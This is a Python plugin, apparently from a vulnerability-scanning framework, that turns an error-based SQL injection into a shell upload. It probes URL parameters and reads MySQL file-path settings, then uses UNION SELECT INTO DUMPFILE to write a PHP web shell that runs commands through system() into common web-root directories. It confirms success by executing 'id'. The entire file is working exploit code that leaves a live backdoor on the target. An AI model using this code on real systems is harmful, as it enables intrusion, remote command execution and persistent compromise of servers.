"""Write a PHP shell through the injection.

INTO DUMPFILE is used rather than INTO OUTFILE because DUMPFILE writes a single
row verbatim, so the file contains the payload and nothing else. The value is
replaced with a negative number first, which keeps the real row off the result
and leaves only the injected one.

Directories can be supplied by hand through XHG_SHELL_DIR, separated by commas or
semicolons; those are tried before any guess. XHG_SHELL_URL sets the URL prefix
used to fetch the file back, for the case where the directory sits under a
sub-path. Without it the leaf of the directory and the site root are both tried.

A random file name avoids collisions, and every attempt is confirmed by
requesting the file back; nothing is reported as written until it answers.

The shell accepts ?c= and runs the command through system().
"""

from __future__ import annotations

import os
import re
import secrets
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_PATHS = 20
COMMENTS = ("-- -", "#")
FILLERS = ("-9603", "0")
SPACE = " "

PATHS = (
    "/var/www/html/",
    "/var/www/html/public/",
    "/var/www/html/app/",
    "/var/www/public/",
    "/var/www/",
    "/usr/local/apache2/htdocs/",
    "/opt/lampp/htdocs/",
    "/srv/www/htdocs/",
    "/var/www/htdocs/",
    "/www/",
    "/web/",
)

MARKERS = (
    "you have an error in your sql syntax",
    "sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "syntax error at or near",
    "sqlstate[",
)

SHELL = "<?php echo 0x4f4b; system($_REQUEST['c']); ?>"


def _marker(text: str) -> str:
    low = text.lower()
    for marker in MARKERS:
        if marker in low:
            return marker
    return ""


def _rebuild(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rebuilt = [(key, value if key == name else old) for key, old in pairs]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(rebuilt, quote_via=quote), ""))


def _value(url: str, name: str) -> str:
    for key, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        if key == name:
            return value
    return ""


def _origin(url: str) -> str:
    parts = urlsplit(url)
    return f"{parts.scheme}://{parts.netloc}"


def _custom_dirs() -> list:
    raw = os.environ.get("XHG_SHELL_DIR", "") or ""
    out = []
    for item in raw.replace(";", ",").split(","):
        item = item.strip()
        if item:
            out.append(item if item.endswith("/") else item + "/")
    return out


def _url_bases(folder: str, origin: str) -> list:
    bases = []
    explicit = (os.environ.get("XHG_SHELL_URL", "") or "").strip()
    if explicit:
        bases.append(explicit if explicit.endswith("/") else explicit + "/")
    leaf = folder.rstrip("/").rsplit("/", 1)[-1]
    if leaf and leaf not in ("html", "public", "www", "htdocs", "web"):
        bases.append(origin + "/" + leaf + "/")
    bases.append(origin + "/")
    return bases


class SqliShell(PocPlugin):
    id = "poc.sqli_shell"
    name = "SQL injection (shell upload)"
    description = "Writes a PHP shell through INTO DUMPFILE and verifies it."
    version = "1.1.0"
    order = 43
    needs = ("crawl",)
    min_budget = 300

    def run(self, ctx: PocContext) -> None:
        targets = [item.url for item in ctx.endpoints() if item.params]
        own = ctx.config.get("url") or ctx.target
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        for url in targets[:4]:
            found = self._break(ctx, url)
            if found is None:
                continue
            name, quote_char, value, comment = found
            self._write(ctx, url, name, quote_char, value, comment)
            return

        ctx.emit(
            title="No injection point for a shell upload",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
            category="poc.sqli", url=str(own or ""), method="GET",
            description="No parameter broke in a way a comment could heal, so "
                        "the shell was not attempted.",
            impact="Nothing written.",
            remediation="Check the injection by hand first.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "shell"])

    # -- injection point -------------------------------------------------- #

    def _break(self, ctx: PocContext, url: str):
        names = [k for k, _ in parse_qsl(urlsplit(url).query,
                                        keep_blank_values=True)][:10]
        for name in names:
            original = _value(url, name)
            for value in FILLERS + (original,):
                ref = ctx.http.get(_rebuild(url, name, value))
                if ref is None or ref.blocked or ref.error:
                    continue
                for quote_char in ("'", '"'):
                    broken = ctx.http.get(_rebuild(url, name, value + quote_char))
                    if broken is None or broken.blocked or broken.error:
                        continue
                    if not _marker(broken.text) and broken.status == ref.status:
                        continue
                    for comment in COMMENTS:
                        healed = ctx.http.get(
                            _rebuild(url, name, value + quote_char + comment))
                        if healed is None or healed.error or healed.blocked:
                            continue
                        if healed.status == ref.status and not _marker(healed.text):
                            return name, quote_char, value, comment
        return None

    # -- write ------------------------------------------------------------ #

    def _read(self, ctx: PocContext, url: str, name: str, value: str,
              quote_char: str, comment: str, expression: str) -> str:
        payload = (f"{value}{quote_char}{SPACE}UNION{SPACE}ALL{SPACE}SELECT{SPACE}"
                   f"{expression}{comment}")
        probe = ctx.http.get(_rebuild(url, name, payload))
        if probe is None or probe.error or probe.blocked:
            return ""
        found = re.search(r"XHG\[([^\]]*)\]", probe.text)
        return found.group(1).strip() if found else ""

    def _candidates(self, ctx: PocContext, url: str, name: str, value: str,
                    quote_char: str, comment: str):
        free = self._read(ctx, url, name, value, quote_char, comment,
                          "CONCAT(0x5848475b,@@secure_file_priv,0x5d)")
        data = self._read(ctx, url, name, value, quote_char, comment,
                          "CONCAT(0x5848475b,@@datadir,0x5d)")
        base = self._read(ctx, url, name, value, quote_char, comment,
                          "CONCAT(0x5848475b,@@basedir,0x5d)")

        paths = _custom_dirs()
        if free and free not in ("", "NULL"):
            paths.append(free if free.endswith("/") else free + "/")
        for item in (data, base):
            if item and item not in ("", "NULL"):
                paths.append(item if item.endswith("/") else item + "/")
        paths.extend(PATHS)

        seen = []
        for item in paths:
            if item not in seen:
                seen.append(item)
        return free, seen[:MAX_PATHS]

    def _write(self, ctx: PocContext, url: str, name: str, quote_char: str,
               value: str, comment: str) -> None:
        free, paths = self._candidates(ctx, url, name, value, quote_char, comment)
        if free == "NULL":
            ctx.emit(
                title="Shell upload blocked: secure_file_priv is NULL",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="high",
                category="poc.sqli", url=url, method="GET",
                description="secure_file_priv is NULL, so no file may be "
                            "written from SQL at all.",
                impact="Injection still reads data, but no shell can be dropped.",
                remediation="Use an existing upload form instead.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "shell"])
            return

        filename = "xhg" + secrets.token_hex(3) + ".php"
        payload_hex = SHELL.encode().hex()
        origin = _origin(url)
        tried = []

        for folder in paths:
            target = folder + filename
            statement = (f"{value}{quote_char}{SPACE}UNION{SPACE}ALL{SPACE}"
                         f"SELECT{SPACE}0x{payload_hex}{SPACE}INTO{SPACE}"
                         f"DUMPFILE{SPACE}'{target}'{comment}")
            probe = ctx.http.get(_rebuild(url, name, statement))
            if probe is None or probe.error or probe.blocked:
                continue
            if _marker(probe.text):
                tried.append(target + " (ditolak)")
                continue

            for prefix in _url_bases(folder, origin):
                shell_url = prefix + filename
                check = ctx.http.get(shell_url)
                if check is None or check.error or "OK" not in check.text:
                    continue

                run = ctx.http.get(shell_url + "?c=id")
                out = run.text if run is not None and not run.error else ""

                ctx.emit(
                    title="PHP shell written through the injection",
                    severity=Severity.CRITICAL, status=Status.CONFIRMED,
                    confidence="high", category="poc.sqli", url=shell_url,
                    method="GET",
                    evidence=(f"path     : {target}\n"
                              f"shell    : {shell_url}\n"
                              f"check    : OK\n"
                              f"c=id     : {' '.join(out.split())[:200]}"),
                    description="INTO DUMPFILE wrote a PHP file into a reachable "
                                "directory and the file answered, so the host is "
                                "under control through the web server.",
                    impact="Arbitrary command execution as the web user.",
                    remediation="Prepare statements, and drop the FILE privilege "
                                "from the application account if unused.",
                    cwe="CWE-89", owasp="A03:2021",
                    tags=["sqli", "shell", "rce"])
                return

            tried.append(target + " (ditulis, tidak terjangkau)")

        ctx.emit(
            title="Injection confirmed but no writable web path found",
            severity=Severity.MEDIUM, status=Status.LIKELY, confidence="medium",
            category="poc.sqli", url=url, method="GET",
            evidence=("secure_file_priv: " + (free or "empty")
                      + "\ntried: " + ", ".join(tried or paths)),
            description="The file was written into no candidate directory, or "
                        "the directory is not reachable over HTTP. Set "
                        "XHG_SHELL_DIR to a known path, and XHG_SHELL_URL when "
                        "it sits under a sub-path.",
            impact="Shell upload needs a known document root.",
            remediation="Write to the path shown by secure_file_priv and fetch "
                        "it from there.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "shell"])
